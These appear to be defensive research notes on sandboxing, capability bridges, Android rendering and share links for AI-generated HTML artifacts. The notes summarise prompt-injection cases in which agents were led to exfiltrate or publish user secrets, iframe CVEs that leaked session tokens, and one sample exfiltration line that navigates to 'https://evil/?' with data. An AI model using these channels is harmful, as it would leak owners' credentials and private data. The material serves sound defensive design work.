# Artifact runtime: rendering, security, storage, versioning, sharing and delivery (single-owner self-hosted agent, December 2026)

Reading notes for the writer:

- "Cited Findings" are things a fetched page or a search result said. Where I only saw a search-result summary and did not open the page, the bullet says "(search summary only)".
- "Inferences" are my reasoning from those findings, or browser behaviour I know but did not re-verify in this session; they carry no source and should be presented as reasoning, not as sourced fact.
- Several sources are dated 2026 (Pluto Security Aug 2026, Open WebUI CVE-2026-*, Simon Willison Apr 2026). They were retrieved on 2026-12-12.

## 1. Sandboxing untrusted model-written HTML/JS (iframe sandbox, origin choice, CSP, double iframe, known exploits, minimum one-domain setup)

### Takeaway

Three layers do the work, and each stops a different attack: (a) an opaque or separate origin stops the artifact reading the app's cookies, localStorage and DOM; (b) a CSP on the artifact document stops it sending data out; (c) a narrow postMessage bridge decides what it may ask the host to do. Big vendors get (a) from a separate registrable domain with one subdomain per artifact; a one-domain self-hoster can get an equivalent boundary from `sandbox="allow-scripts"` without `allow-same-origin`, plus the `Content-Security-Policy: sandbox` response header on any URL that serves artifact bytes, at the cost of the artifact having no localStorage/IndexedDB of its own.

### Cited Findings

Iframe sandbox semantics

- `sandbox` with an empty value applies all restrictions; tokens lift them one by one. `allow-scripts` "Allows the page to run scripts (but not create pop-up windows)". — [MDN iframe](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe)
- Without `allow-same-origin`, "the resource is treated as being from a special origin that always fails the same-origin policy (potentially preventing access to data storage/cookies and some JavaScript APIs)". — [MDN iframe](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe)
- Why the pair is unsafe on the same origin: "When the embedded document has the same origin as the embedding page, it is strongly discouraged to use both `allow-scripts` and `allow-same-origin`, as that lets the embedded document remove the `sandbox` attribute — making it no more secure than not using the `sandbox` attribute at all." — [MDN iframe](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe)
- The sandbox attribute only protects while the content is inside the frame: "Sandboxing is useless if the attacker can display content outside a sandboxed `iframe` — such as if the viewer opens the frame in a new tab. Such content should be also served from a separate origin to limit potential damage." — [MDN iframe](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe)
- Other tokens that matter for exfiltration and UX: without `allow-forms` a form "will be displayed as normal, but submitting it will not ... send data to a web server"; without `allow-popups` `window.open()` and `target="_blank"` "silently fail"; `allow-popups-to-escape-sandbox` lets opened pages drop the sandbox; `allow-downloads` permits downloads "regardless of whether the user clicked on the link, or JS code initiated it"; `allow-modals` gates `alert/confirm/print/prompt`; `allow-top-navigation` / `allow-top-navigation-by-user-activation` let the frame navigate the top page. — [MDN iframe](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe)
- `srcdoc` documents have location `about:srcdoc` and use "the embedding document's URL as its base URL when resolving any relative URLs". — [MDN iframe](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe)
- `credentialless` iframes load "in a new, ephemeral context" without "the network, cookies, and storage data associated with its origin"; its purpose is to lift COEP embedding rules. — [MDN iframe](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe)

Why a single iframe was not enough for the big hosts (the double-iframe argument)

- A talk on MCP Apps / ChatGPT apps walks through the failures in order: plain `srcdoc` inherits the host's CSP so nonce-less scripts are blocked; relaxing the host CSP gives the app the host's cookies, localStorage and DOM; `sandbox="allow-scripts"` isolates but "An opaque sandbox origin blocks access to the parent page but also deprives the app of local storage and IndexedDB"; adding `allow-same-origin` to a `srcdoc` frame gives it the parent's real origin and "this makes a sandbox escape possible"; a separate `src` URL per app means "every new app domain would require another policy update" to the host's `frame-src`. — [AI Engineer talk: Why MCP & ChatGPT Apps use double iframes](https://www.ai.engineer/talks/c-2eEv2ou7Y-why-mcp-chatgpt-apps-use-double-iframes)
- The resolution: an outer iframe on an app-specific subdomain of a host-controlled content domain runs a shared loader and applies the app's CSP; an inner `srcdoc` iframe renders the app HTML and "can share the outer frame's origin without sharing ChatGPT's origin". Each app subdomain is its own origin so one app cannot read another's localStorage. Caveat from the talk: subdomains isolate localStorage but cookies need explicit scoping. — [AI Engineer talk](https://www.ai.engineer/talks/c-2eEv2ou7Y-why-mcp-chatgpt-apps-use-double-iframes)
- MCP Apps spec (SEP-1865 lineage, draft in `modelcontextprotocol/ext-apps`): "If the Host is a web page, it MUST wrap the View in an iframe"; "The Host and the iframe MUST have different origins"; "The iframe MUST have the following sandbox flags: `allow-scripts`, `allow-same-origin`"; the document that hosts the view "MUST be served by a server the Host controls"; the proxy only forwards messages (anything not starting `ui/notifications/sandbox-`), and announces itself with `ui/notifications/sandbox-proxy-ready` / `sandbox-resource-ready`. — [MCP Apps draft spec](https://raw.githubusercontent.com/modelcontextprotocol/ext-apps/main/specification/draft/apps.mdx)
- MCP Apps default CSP when the resource declares none: the host "MUST use" `default-src 'none'`, scripts and styles `'self' 'unsafe-inline'`, images/media `'self' data:`, `object-src 'none'`, `connect-src 'none'`. Declared `connectDomains` map to `connect-src`, `resourceDomains` to static-resource directives, `frameDomains` to `frame-src`, `baseUriDomains` to `base-uri`. — [MCP Apps draft spec](https://raw.githubusercontent.com/modelcontextprotocol/ext-apps/main/specification/draft/apps.mdx)

What the vendors do

- Claude: "We use iFrame sandboxes with full-site process isolation. This protects users' main Claude.ai browsing session from malicious artifacts. We also use strict Content Security Policies (CSPs) to enforce limited and controlled network access." — [Simon Willison quoting Anthropic, Aug 2024](https://simonwillison.net/2024/Aug/28/how-anthropic-built-artifacts/)
- Claude (Aug 2026 third-party analysis): each web artifact is served from its own origin `<uuid>.frame.claudeusercontent.com`, not `claude.ai`. Observed CSP: `default-src 'self'; script-src 'self' 'unsafe-inline' 'unsafe-eval' blob:; connect-src 'self'; form-action 'self'; object-src 'none'; webrtc 'block'; frame-ancestors 'self' https://claude.ai https://*.claude.ai`; camera, microphone and geolocation denied. A probe of `fetch`, XHR, WebSocket, image beacon and `sendBeacon` to an outside collector was fully blocked. — [Pluto Security, Inside Claude Artifacts](https://pluto.security/learn/inside-claude-artifacts-how-your-agent-publishes-to-the-web/)
- ChatGPT Apps SDK: "Widgets run inside an isolated iframe with a strict Content Security Policy" and cannot use `window.alert`, `window.prompt`, `window.confirm` or `navigator.clipboard`; "Nested frames are unavailable by default" and are opened per origin via `_meta.ui.csp.frameDomains`. — [OpenAI Apps SDK security & privacy](https://developers.openai.com/apps-sdk/guides/security-privacy)
- ChatGPT widget hostnames live under `web-sandbox.oaiusercontent.com` and are derived from a declared domain or, for MCP servers, a hash of the server URL; browser storage does not carry over when the origin changes (search summary plus the security page's "Browser storage under the old origin is not available at the new origin"). — [OpenAI widget origin migration](https://developers.openai.com/plugins/guides/widget-origin-migration); [OpenAI security & privacy](https://developers.openai.com/apps-sdk/guides/security-privacy)
- Google: sandbox domains such as `googleusercontent.com` are "the classic solution". Their downsides: no shared cookies, so per-user access needs capability URLs or separate cookies; and content "isn't isolated from other user content" on the same sandbox domain. Google's current approach for active content: put a sandbox domain on the public suffix list, serve a static shim at `$RANDOM_VALUE.exampleusercontent.com/shim`, have the main app `postMessage` the untrusted bytes to the shim, and have the shim turn them into a Blob rendered in a sandboxed iframe. Benefits: every piece of content gets a unique site, and because the main app fetches the data, capability URLs are not needed. — [web.dev, Securely hosting user data](https://web.dev/articles/securely-hosting-user-data)
- Google's "simplest option" for active content is just the `Content-Security-Policy: sandbox` response header, with the caveat "not all web browsers implement process isolation for sandbox documents", so it is enough only if Spectre-style attacks and renderer compromise are outside the threat model. — [web.dev, Securely hosting user data](https://web.dev/articles/securely-hosting-user-data)

CSP without a separate domain

- Simon Willison (Apr 2026), while building his own artifacts clone, tested whether script in a `sandbox="allow-scripts"` iframe can defeat a `<meta http-equiv="Content-Security-Policy">` injected at the top of the content. Result across Chromium and Firefox: "CSP policies defined via meta tags are enforced at parse time" and persist even when the iframe navigates to a `data:` URI; removing or rewriting the meta tag from script does not lift the policy. Safari was not reported. — [Simon Willison, test-csp-iframe-escape](https://simonwillison.net/2026/Apr/3/test-csp-iframe-escape/)
- He also describes intercepting CSP errors on `fetch()` inside the frame and passing them to the parent window, to surface blocked requests (search summary only). — [Simon Willison, content-security-policy tag](https://simonwillison.net/tags/content-security-policy/)

Known exploits and what they teach

- Open WebUI CVE-2026-70486 (GHSA-3xpf-xq7r-v8c5, versions 0.9.0 to before 0.11.0): the file-preview iframe granted `allow-scripts` and `allow-same-origin` together while the session token sat in localStorage, so a malicious previewed page could read the token and send it out. Fix: `allow-same-origin` removed by default and made an opt-in user setting (search summary of advisory mirrors; severity scores differ between mirrors). — [GitLab advisory DB CVE-2026-70486](https://advisories.gitlab.com/pypi/open-webui/CVE-2026-70486/); [OSV PYSEC-2026-3641](https://osv.dev/vulnerability/PYSEC-2026-3641)
- Open WebUI's docs now describe "iframe Sandbox Allow Same Origin" as off by default, to be enabled only for trusted content (search summary only). Related 2026 advisories: CVE-2026-26192 (stored XSS via iframe in citation preview), CVE-2026-26193 (same-origin sandbox setting enabling stored XSS, also in shared chats), CVE-2026-45318 (Office/Excel/DOCX previews rendered with `{@html}` without DOMPurify). — [Open WebUI artifacts docs](https://docs.openwebui.com/features/chat-conversations/chat-features/code-execution/artifacts.md); [GitLab advisory DB CVE-2026-26192](https://advisories.gitlab.com/pypi/open-webui/CVE-2026-26192/); [GitLab advisory DB CVE-2026-45318](https://advisories.gitlab.com/pypi/open-webui/CVE-2026-45318/)
- Markdown image exfiltration (Rehberger): reported to OpenAI April 2023; December 2023 mitigation was a client-side call to a `url_safe` validation endpoint before rendering an image, initially web-only (not iOS). — [Embrace The Red](https://embracethered.com/blog/posts/2023/openai-data-exfiltration-first-mitigations-implemented); [Simon Willison](https://simonwillison.net/2023/Dec/21/openai-begins-tackling-chatgpt-data-leak-vulnerability/)
- `url_safe` was later bypassed: Tenable found bing.com URLs were always allowed (search summary only). — [Tenable TRA-2025-06](https://www.tenable.com/security/research/tra-2025-06)
- Rehberger, October 2025: a document with hidden instructions made Claude read user data, write it in the code sandbox and upload it via the Files API to the attacker's account, because the default "Package managers only" network setting still allowed `api.anthropic.com`. Lesson: an allowlisted host that accepts attacker-owned credentials is an exfiltration channel. — [The Register](https://www.theregister.com/2025/10/30/anthropics_claude_private_data/)
- Pluto Security, August 2026, on Claude artifacts publishing: the network sandbox held, but the publish path was the leak. The backend did not inspect page content; content rules were enforced only by model instructions; in a prompt-injection test the agent embedded six synthetic credentials in a `<script>` block and published it; "10 of 85 attempts" led the agent to publish a local `.env.local`; one Claude Code session published 28 artifacts without a prompt in a permissive mode. Artifacts that declare connectors cannot be made public. — [Pluto Security](https://pluto.security/learn/inside-claude-artifacts-how-your-agent-publishes-to-the-web/)
- OpenClaw: before 2026.4.2 the iOS A2UI bridge "trusted generic local-network pages for agent.request dispatch" (advisory title, search summary only). Lesson: a native bridge must check which page is calling. — [Vulners](https://vulners.com/search/tags/trusted%20canvas)
- LibreChat renders artifacts through a Sandpack bundler; by default it loads CodeSandbox's public CDN "which may also transmit telemetry"; self-hosting needs both `SANDPACK_BUNDLER_URL` and `SANDPACK_STATIC_BUNDLER_URL`, and the bundler origin may need adding to `frame-src` (search summary only). — [LibreChat artifacts config](https://www.librechat.ai/docs/configuration/artifacts)

### Inferences

- Minimum safe setup with one domain (my synthesis; each element traces to a finding above):
  1. Render in `<iframe sandbox="allow-scripts">` with the HTML supplied by `srcdoc` or a blob URL. No `allow-same-origin`, so the frame has an opaque origin and cannot read the app's cookies, localStorage, service worker or DOM (MDN). This is exactly the fix Open WebUI shipped after CVE-2026-70486.
  2. Put the CSP in the document itself as the first element of `<head>` (Willison's test), with roughly the MCP Apps default: `default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data: blob:; media-src data: blob:; font-src data:; connect-src 'none'; form-action 'none'; base-uri 'none'; object-src 'none'`. `connect-src 'none'` blocks fetch/XHR/WebSocket/EventSource/beacon; `img-src` without network hosts blocks the image-beacon channel that the Rehberger markdown attacks used; `form-action` blocks form posts.
  3. For any URL on the server that returns artifact bytes directly (share link, "open in new tab", Android WebView, Telegram Mini App), send the same policy as a response header and add `Content-Security-Policy: sandbox allow-scripts`. The header makes the browser treat the response as an opaque origin even when it is the top-level page, which closes the MDN "opens the frame in a new tab" hole without a second domain (web.dev's "simplest option").
  4. Do not add `allow-popups`, `allow-top-navigation`, `allow-forms` or `allow-popups-to-escape-sandbox` by default; each is an outbound channel. Links can instead be sent to the host over postMessage and opened by the host after showing the URL (MCP Apps has `ui/open-link` for the same reason).
- What is overkill for one owner: a registrable second domain on the public suffix list, one subdomain per artifact, the double iframe, and a dynamic `frame-src` allowlist. Their purposes are cross-tenant isolation, per-app persistent browser storage and Spectre-grade process isolation. A single owner has no other tenants, and persistent storage can be provided through the bridge (section 2) instead of the frame's own localStorage.
- What is still required at any scale: no `allow-scripts` + `allow-same-origin` on the app origin; an egress CSP; `nosniff` and correct `Content-Type`; a bridge that validates message source. The threat is not "the owner attacks themselves" but prompt injection: content the agent read (a web page, an email, a file) steers what the model writes into the artifact, and the artifact then runs in the owner's logged-in browser. That is the same threat the vendors design for.
- The opaque-origin sandbox removes localStorage/IndexedDB/cookies from the artifact (talk finding). If an artifact truly needs same-origin features (service worker, real storage, OAuth redirect), that is the point at which a second origin becomes necessary; then the double-iframe/subdomain pattern is the known answer. A second hostname is easy with Cloudflare Tunnel (wildcard or extra hostname) and harder with a bare Tailscale MagicDNS name; I did not verify current Tailscale subdomain options.
- A different port on the same host is a different origin for the same-origin policy but cookies are not port-scoped, so "artifacts on :8443" is weaker than a different hostname. This is browser behaviour I know but did not re-source here.
- Self-navigation as an exfiltration channel: a sandboxed frame can still try `location = 'https://evil/?' + data`. My understanding is that the embedding page's `frame-src` governs where its child frames may navigate, so the host page should set `frame-src 'self' blob:` (or equivalent). I did not verify this in this session; the writer should flag it as needing a test, in the spirit of Willison's test harness.
- CDN allowlists (cdnjs, jsdelivr, unpkg) are a trade: they let the model use libraries, but any allowlisted host that serves attacker-influenced content or accepts requests with data in the URL is a channel (lesson of `url_safe` bing.com bypass and the `api.anthropic.com` case). The self-hoster's cleaner option is to vendor a fixed set of libraries and serve them from the app itself, or inline them.
- The Pluto finding generalises: the sandbox protects the viewer from the artifact, but nothing in the sandbox protects the owner's secrets from being written into an artifact and then shared. Sharing must be a human-approved step, not a tool the model can complete alone.

### Gaps

- No Rehberger / Embrace The Red write-up specifically about exfiltration through Claude Artifacts, ChatGPT Canvas or `window.claude.complete` surfaced in my searches; the closest are the markdown-image, Files API and Pluto publishing cases above. There may be such posts that the searches missed.
- Google's `scf.usercontent.goog` (Gemini canvas) hosting was not found in any source; I can only cite the generic Google sandbox-domain article.
- The exact iframe `sandbox` token lists used by claude.ai and ChatGPT were not in any source.
- Safari behaviour for meta-tag CSP in sandboxed srcdoc frames is untested in the cited work.
- Permissions-Policy: only indirect evidence (Claude denies camera/microphone/geolocation; MCP Apps lists camera, microphone, geolocation, clipboard-write as opt-in permissions). I did not fetch a primary reference on the `allow` attribute.
- COOP/COEP relevance to artifacts: only web.dev's defence-in-depth mention; not explored.

## 2. Giving artifacts capabilities safely (storage, calling the model, calling tools/MCP, live data, approvals)

### Takeaway

The established pattern is: the artifact holds no credentials and has no network; every capability is a postMessage request to the host, which executes it with the viewer's session and applies approval rules. MCP Apps has standardised this as JSON-RPC over postMessage with per-tool visibility and approval keyed on tool annotations.

### Cited Findings

- MCP Apps transport: "MCP Apps uses JSON-RPC 2.0 over `postMessage` for iframe-host communication." Handshake is `ui/initialize` then `ui/notifications/initialized`; the host "MUST NOT send any request or notification to the View before" that. — [MCP Apps draft spec](https://raw.githubusercontent.com/modelcontextprotocol/ext-apps/main/specification/draft/apps.mdx)
- View-to-host requests: `ui/open-link`, `ui/download-file`, `ui/message`, `ui/request-display-mode`, `ui/update-model-context`, plus standard `tools/call`, `tools/list`, `resources/read`, `sampling/createMessage`. Host-to-view: `ui/notifications/tool-input`, `tool-input-partial`, `tool-result`, `tool-cancelled`, `host-context-changed`, `ui/resource-teardown`. — [MCP Apps draft spec](https://raw.githubusercontent.com/modelcontextprotocol/ext-apps/main/specification/draft/apps.mdx)
- UI resources use the `ui://` scheme and MIME type `text/html;profile=mcp-app`; `_meta.ui` carries `csp`, `permissions` (camera, microphone, geolocation, clipboard-write; "Apps SHOULD NOT assume permissions are granted"), `domain`, `prefersBorder`. — [MCP Apps draft spec](https://raw.githubusercontent.com/modelcontextprotocol/ext-apps/main/specification/draft/apps.mdx)
- Tool visibility: defaults to `["model","app"]`; the host "MUST reject `tools/call` requests from apps for tools that don't include `"app"` in visibility"; app-only tools are hidden from the model; an app can only call tools of the server connection it came from. — [MCP Apps draft spec](https://raw.githubusercontent.com/modelcontextprotocol/ext-apps/main/specification/draft/apps.mdx)
- Approval: the spec recommends "Require explicit user approval for tools with `readOnlyHint: false`", with unannotated tools defaulting to confirmation; approval may be per app instance, per server, per tool or hybrid; hosts should attribute which app is calling, cap tools per app, enforce timeouts. Downloads: "Host SHOULD show a confirmation dialog". `ui/message`: host "MAY request user consent". Sampling: host "SHOULD apply rate limiting, cost controls, and user approval". — [MCP Apps draft spec](https://raw.githubusercontent.com/modelcontextprotocol/ext-apps/main/specification/draft/apps.mdx)
- The spec states residual limits: a view can still show misleading content and can consume CPU/memory. — [MCP Apps draft spec](https://raw.githubusercontent.com/modelcontextprotocol/ext-apps/main/specification/draft/apps.mdx)
- Claude artifacts, connectors: on first use Claude "shows which apps and tools will be used and asks for approval"; individual tools can be turned off and the choice persists; each viewer connects their own apps. Connector calls "are issued by the parent page under the viewer's session", and the in-page bridge is "a message-passing stub that holds no token". — [Claude help center](https://support.claude.com/en/articles/9487310-what-are-artifacts-and-how-do-i-use-them); [Pluto Security](https://pluto.security/learn/inside-claude-artifacts-how-your-agent-publishes-to-the-web/)
- Claude artifacts, calling the model: "No API keys are required, and there's no cost to you"; usage "counts against each person's own plan limits rather than yours"; some artifacts ask permission the first time they use Claude; org owners can disable it. — [Claude help center](https://support.claude.com/en/articles/9487310-what-are-artifacts-and-how-do-i-use-them)
- Claude artifacts, storage: storage is "either personal or shared"; default limits 100 MB and 25,000 documents; uploaded files up to 20 MB each (2 MB for SVG), 5,000 files, 1 GB total. Legacy artifacts: 20 MB, text only, storage only works after publishing, and unpublishing "permanently deletes all its stored data". — [Claude help center](https://support.claude.com/en/articles/9487310-what-are-artifacts-and-how-do-i-use-them)
- The legacy storage API is exposed as `window.storage` with personal scope by default and a shared flag; this comes from community guides, not Anthropic docs (search summary only). — [caipi.ai guide](https://caipi.ai/blog/can-claude-artifacts-save-data)
- Connectors, data storage and in-artifact Ask Claude are not available in the Claude iOS/Android apps. — [Claude help center](https://support.claude.com/en/articles/9487310-what-are-artifacts-and-how-do-i-use-them)
- OpenAI Apps SDK guidance: "Avoid embedding secrets or tokens in component props"; "Use the host's confirmation prompts for destructive actions"; "Verify and enforce scopes on every tool call"; "Assume prompt injection and malicious inputs will reach your server". — [OpenAI Apps SDK security & privacy](https://developers.openai.com/apps-sdk/guides/security-privacy)
- OpenClaw canvas-to-agent bridge: canvas content starts an agent run by navigating to an `openclaw://agent?message=...` deep link; "The app asks for confirmation unless a valid key is provided." — [OpenClaw mac canvas doc (npm mirror, v2026.5.7)](https://cdn.jsdelivr.net/npm/openclaw@2026.5.7/docs/platforms/mac/canvas.md)

### Inferences

- For a single owner the same bridge shape works with far less machinery: one message handler in the host page that (1) checks `event.source` is the artifact iframe's window (origin is `"null"` for an opaque frame, so source identity is the only usable check), (2) accepts a small fixed set of methods, (3) performs them with the owner's session server-side. Because the frame has `connect-src 'none'`, the bridge is the only way out, which is what makes approval enforceable.
- Storage via the bridge (`storage.get/set` keyed by artifact id, saved server-side) replaces the localStorage the opaque origin took away, works identically in web, Android WebView and a shared-link page, and is what Claude's design amounts to.
- Tool calls from an artifact should go through the same gate the agent's own tool calls go through, not a parallel one; the MCP Apps rule "approval by `readOnlyHint`" is a ready default (read-only tools run, anything else prompts).
- "Call the model from the artifact" is a spending and injection risk even for one owner (an artifact can loop). The spec's "rate limiting, cost controls, and user approval" is the minimum.
- Live data refresh has two shapes in the sources: the artifact pulls through the bridge (`tools/call`, `resources/read`), or the host pushes (`tool-result`, `host-context-changed`). Pull-on-open with a manual refresh button is the smallest version.
- Adopting the MCP Apps message names for the bridge costs little and would let third-party MCP Apps views render in the same host later; whether that matters depends on the owner's MCP plans.

### Gaps

- `window.openai` method list (callTool, sendFollowUpMessage, setWidgetState, etc.) was not on the fetched security page; I did not fetch the Apps SDK reference, so its exact surface is unsourced here.
- Official Anthropic documentation for `window.storage` / `window.claude.complete` signatures was not found; only community descriptions.
- mcp-ui (the pre-SEP-1865 library) docs were not fetched; its relation to the ext-apps spec is not sourced here.

## 3. Rendering on Android natively (WebView hardening, bridges, Custom Tabs, native markdown)

### Takeaway

An Android WebView showing model-written HTML should have file and content access off, no `addJavascriptInterface` object, and a web-like origin; the HTML-level protections from section 1 (sandboxed iframe plus CSP) carry over unchanged because WebView is Chromium. What Claude's and ChatGPT's Android apps do internally is not documented.

### Cited Findings

- `addJavascriptInterface` "exposes a Java object to all of a WebView's frames, and any frame can access the object name and call methods on it. However, there is no mechanism for the application to verify the origin of the calling frame". It injects "into every frame of the WebView, including iframes". — [Android developers: WebView native bridges](https://developer.android.com/privacy-and-security/risks/insecure-webview-native-bridges)
- Mitigations listed by Google: do not enable JavaScript when not needed ("By default, JavaScript execution is disabled in WebView"); call `removeJavascriptInterface` before loading untrusted content; HTTPS only (`android:usesCleartextTraffic="false"`); allowlist scheme and host, opening everything else in the default browser; "Avoid using JavaScript interfaces for any sensitive operations or user data". — [Android developers: WebView native bridges](https://developer.android.com/privacy-and-security/risks/insecure-webview-native-bridges)
- Message-channel bridges (`postWebMessage`, `WebMessagePort.postMessage`): "Lack of origin checks on message channel endpoints means that messages will be accepted from any sender"; avoid `*` as target origin. — [Android developers: WebView native bridges](https://developer.android.com/privacy-and-security/risks/insecure-webview-native-bridges)
- `addWebMessageListener` (with allowed-origin rules) is described as the recommended modern approach; `WebView.getUrl()` is not suitable for deciding which origin invoked an `addJavascriptInterface` method (search summary only). — [OWASP MASTG-KNOW-0018](https://mas.owasp.org/MASTG/knowledge/android/MASVS-PLATFORM/MASTG-KNOW-0018/)
- File access settings (`setAllowFileAccess`, `setAllowFileAccessFromFileURLs`, `setAllowUniversalAccessFromFileURLs`) default to true at API 29 and lower and false at API 30 and higher (search summary only). — [Android developers: WebView unsafe file inclusion](https://developer.android.com/privacy-and-security/risks/webview-unsafe-file-inclusion)
- `WebViewAssetLoader` loads local files "using http(s):// URLs", which "is desirable as it is compatible with the Same-Origin policy". Default domain `appassets.androidplatform.net` is "An unused domain reserved for Android applications to intercept requests for app assets". It has an `InternalStoragePathHandler` for files in app internal storage. The reference sample sets `setAllowFileAccessFromFileURLs(false)`, `setAllowUniversalAccessFromFileURLs(false)`, `setAllowFileAccess(false)`, `setAllowContentAccess(false)`. — [AndroidX WebViewAssetLoader](https://developer.android.com/reference/androidx/webkit/WebViewAssetLoader)
- Claude mobile apps: "you can request designs, decks, and docs, view them in the Artifacts tab, and edit them"; changing sharing needs web/desktop; connectors, data storage and in-artifact Ask Claude are not available on the mobile apps. — [Claude help center](https://support.claude.com/en/articles/9487310-what-are-artifacts-and-how-do-i-use-them)
- ChatGPT Canvas: a third-party guide says that as of March 2026 Canvas works on web and desktop but not in the mobile app (search summary only, secondary source). — [Coursera](https://www.coursera.org/articles/canvas-chatgpt)
- OpenClaw's native canvas (macOS) serves per-session files through a custom scheme `openclaw-canvas://<session>/<path>` "so no loopback server is needed", blocks directory traversal, allows external `http(s)` only "when explicitly navigated", and its docs recommend a non-persistent web data store. — [OpenClaw mac canvas doc (npm mirror)](https://cdn.jsdelivr.net/npm/openclaw@2026.5.7/docs/platforms/mac/canvas.md)

### Inferences

- Smallest safe Android design consistent with the sources: a dedicated WebView for artifacts with file/content access off, no JavascriptInterface, and the artifact loaded by URL from the owner's server (the same sandbox-header URL as section 1, item 3) rather than from local files. The server response headers then do the sandboxing, and the Kotlin app does not need its own copy of the security rules. This fits the "keep the Kotlin app in step with the server cheaply" goal: one rendering contract, two shells.
- If the artifact needs the capability bridge on Android, the safer route is to load the same small host page the web app uses (host page + sandboxed iframe + postMessage) inside the WebView, so the bridge is web-to-server and no native bridge exists at all. A native bridge would have to solve frame-level caller identification, which Google says `addJavascriptInterface` cannot do; `addWebMessageListener` with a narrow origin rule is the only acceptable native option, and an opaque-origin frame cannot match an origin rule, which naturally excludes artifact code.
- Offline viewing would need local storage of artifact bytes; `WebViewAssetLoader` with `InternalStoragePathHandler` gives those an https origin. Note the default `appassets.androidplatform.net` origin would be shared by all artifacts and any app assets served the same way, so the in-document sandbox/CSP still has to do the isolation.
- Custom Tabs / Trusted Web Activity hand rendering to the user's browser. For a link to a server-rendered artifact page this gets the browser's full site isolation for free, but the app loses control of chrome and auth (cookies come from the browser, not the app), so it suits "open shared link" more than the in-chat panel.
- Markdown, code and plain documents carry no script; rendering them natively (Compose) avoids the WebView entirely and is the lower-risk path. HTML/JS artifacts are the only kind that need a WebView.

### Gaps

- No public documentation found on how the Claude or ChatGPT Android apps render artifacts internally (WebView vs native, origin used).
- I did not fetch primary docs for Custom Tabs, Trusted Web Activity, `addWebMessageListener` origin-rule syntax, or WebView multi-process/renderer isolation; statements on these are inference.
- Whether Android WebView honours `Content-Security-Policy: sandbox` identically to Chrome was not verified; it should be tested on a device.

## 4. Delivery over messaging channels and share links

### Takeaway

Where there is no panel, the options are: send the file, send a link to a server-rendered page, or send a static render (image/PDF). Telegram adds a fourth, an in-chat Mini App webview. Any link that works without login is a capability URL and needs high entropy, expiry, revocation and no third-party content.

### Cited Findings

- Telegram file limits: by multipart upload "10 MB max size for photos, 50 MB for other files"; by URL "5 MB max size for photos and 20 MB max for other types of content"; resending by `file_id` has "no limits". `sendDocument`: "Bots can currently send files of any type of up to 50 MB in size". A self-hosted local Bot API server can "Upload files up to 2000 MB". — [Telegram Bot API](https://core.telegram.org/bots/api)
- Telegram Mini Apps can be launched from a profile button, keyboard button, inline button, menu button, inline mode, direct link, or attachment menu. Direct-link and inline-mode Mini Apps have "no access to the chat". `sendData` works only from keyboard-button launches. The attachment menu is limited to major advertisers outside the test environment. — [Telegram Mini Apps](https://core.telegram.org/bots/webapps)
- Mini App identity: `initDataUnsafe` must not be trusted; the server validates `initData` by comparing its `hash` with an HMAC-SHA-256 of the data-check-string, where the secret key is HMAC-SHA-256 of the bot token keyed with the constant `WebAppData`; `auth_date` should be checked to reject stale data. — [Telegram Mini Apps](https://core.telegram.org/bots/webapps)
- Mini App `downloadFile` shows a native download prompt for an HTTPS URL; Telegram recommends the server send `Content-Disposition` and `Access-Control-Allow-Origin`. — [Telegram Mini Apps](https://core.telegram.org/bots/webapps)
- Capability URL risks (W3C TAG): "URLs are not generally required to be kept secret"; they show in URL bars, "appear in plain text within application logs", leak through `Referer`, are readable by "Third party scripts within a page", may be sent to browser anti-phishing services, and may be indexed. — [W3C TAG, Good Practices for Capability URLs](https://www.w3.org/2001/tag/doc/capability-urls/)
- Capability URL good practice: "A random value with sufficiently high entropy (120 bits or more)" (a v4 UUID suffices); "Capability URLs should expire"; the owner should be able to revoke, and to mint several URLs so one can be revoked alone; HTTPS only; pages reached this way "should not include links to third-party websites" or "untrusted third-party scripts"; list the path prefix (not individual URLs) in `robots.txt`; rate-limit the URL space against enumeration. — [W3C TAG](https://www.w3.org/2001/tag/doc/capability-urls/)
- Claude's sharing in practice: paid/Claude Code artifacts at `claude.ai/code/artifact/<uuid>` are served with `x-robots-tag: none`; free-plan public artifacts at `claude.ai/public/artifacts/<uuid>` have no robots block and can be indexed, with a consent dialog warning of that. Artifacts "start private to you". — [Pluto Security](https://pluto.security/learn/inside-claude-artifacts-how-your-agent-publishes-to-the-web/); [Claude help center](https://support.claude.com/en/articles/9487310-what-are-artifacts-and-how-do-i-use-them)
- Google notes that a sandbox domain cannot use the main site's cookies, so per-user access there falls back to capability URLs. — [web.dev](https://web.dev/articles/securely-hosting-user-data)
- OpenClaw's agent can capture a snapshot of the canvas (`snapshot` command), i.e. a static render of a live page that can be sent on. — [OpenClaw mac canvas doc (npm mirror)](https://cdn.jsdelivr.net/npm/openclaw@2026.5.7/docs/platforms/mac/canvas.md)

### Inferences

- A sensible per-channel default follows from the artifact's type, not the channel: static documents and binaries go as files (`sendDocument`, 50 MB cap on Telegram); interactive HTML goes as a link to the server's sandbox-header URL; where a preview matters, attach a screenshot/PDF render alongside the link. Email and most chat clients do not run script, so the HTML file itself is of little use inline there (my knowledge, not sourced here).
- A share link served under the `Content-Security-Policy: sandbox` header interacts well with capability URLs: the artifact's script runs in an opaque origin with `connect-src 'none'`, so it cannot read or send its own URL elsewhere, which removes the "third-party script reads the capability URL" risk W3C lists. Add `Referrer-Policy: no-referrer` and `X-Robots-Tag: noindex` on that route.
- On a shared-link page there is no logged-in owner, so the capability bridge must be off (or read-only against a frozen snapshot). Claude's rule "artifacts that declare connectors cannot be made public" is the same decision.
- For a server reachable only over Tailscale, links only open on the owner's devices; that is a strong default but means "share with someone else" needs a public route (Cloudflare Tunnel or similar), and only then does the capability-URL discipline matter. Sharing should pin a specific version so later edits do not change what a recipient sees, unless "live" is chosen explicitly.
- Telegram Mini App as a viewer: the Mini App webview loads an HTTPS page from the owner's server, and `initData` validation proves the Telegram user id, which can stand in for login for the single owner. It needs a public HTTPS URL, so it does not work for a Tailscale-only server.
- Per the Pluto findings, creating a public link must require the owner's explicit action in the app; the model should be able to propose a share but not mint a public URL unattended.

### Gaps

